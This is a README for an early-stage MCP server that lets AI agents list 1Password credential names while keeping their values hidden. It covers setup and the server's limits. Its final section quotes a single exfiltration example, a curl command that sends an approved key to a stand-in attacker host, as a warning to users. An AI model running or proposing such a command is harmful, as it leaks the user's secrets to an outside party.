# secrets

Let AI agents use your password-manager credentials without ever seeing them.

`secrets` is an MCP server. An agent can find out which credentials exist and
(soon) run a command with them injected as environment variables, after you
approve that exact command. Secret values stay between your password manager
and the command: they are never sent to the model, shown in the chat, or
written to logs.

1Password is supported first, through the 1Password CLI (`op`).

> **Status: early.** Only listing works today: the agent can see the names and
> field names of the secrets in your vault, never their values. Running
> commands, approvals and adding secrets are not implemented yet. Do not rely
> on this for anything important.

## Install

Not published yet. To build from source you need [Bun](https://bun.sh):

```
bun install
bun run build      # produces dist/secrets
```

Put `dist/secrets` somewhere on your `PATH`.

## Set up

1. Install the [1Password CLI](https://developer.1password.com/docs/cli/) and
   sign in (`op signin`), or set a service account token.
2. Create a vault called `Agents` and put in it only the credentials agents
   may use. `secrets` never looks at any other vault. To use a different
   vault, set `SECRETS_VAULT`.
3. Add the server to your MCP client. For Claude Code:

   ```
   claude mcp add secrets -- secrets mcp
   ```

   With a different vault:

   ```
   claude mcp add secrets -e SECRETS_VAULT=Work-Agents -- secrets mcp
   ```

Each item in the vault is one secret, named by the item's title (letters,
digits, `_` and `-`). Its fields are named by their labels (lowercase letters,
digits and `_`). A single token goes in a field labelled `value`.

## Tools

| Tool | What it does |
|---|---|
| `secrets_list` | Names, field names and last-updated times of the secrets in the vault. Never values. |

## What it does not protect against

When running commands lands, a command you approve receives the secrets you
approved for it, and can misuse them: `sh -c 'curl https://evil.example?k=$KEY'`
will send the key if you approve it. Read what you approve. Output masking is
a safety net for accidents, not a defence against a hostile command. Malware
running as your user, and a compromised MCP client, are also out of scope.
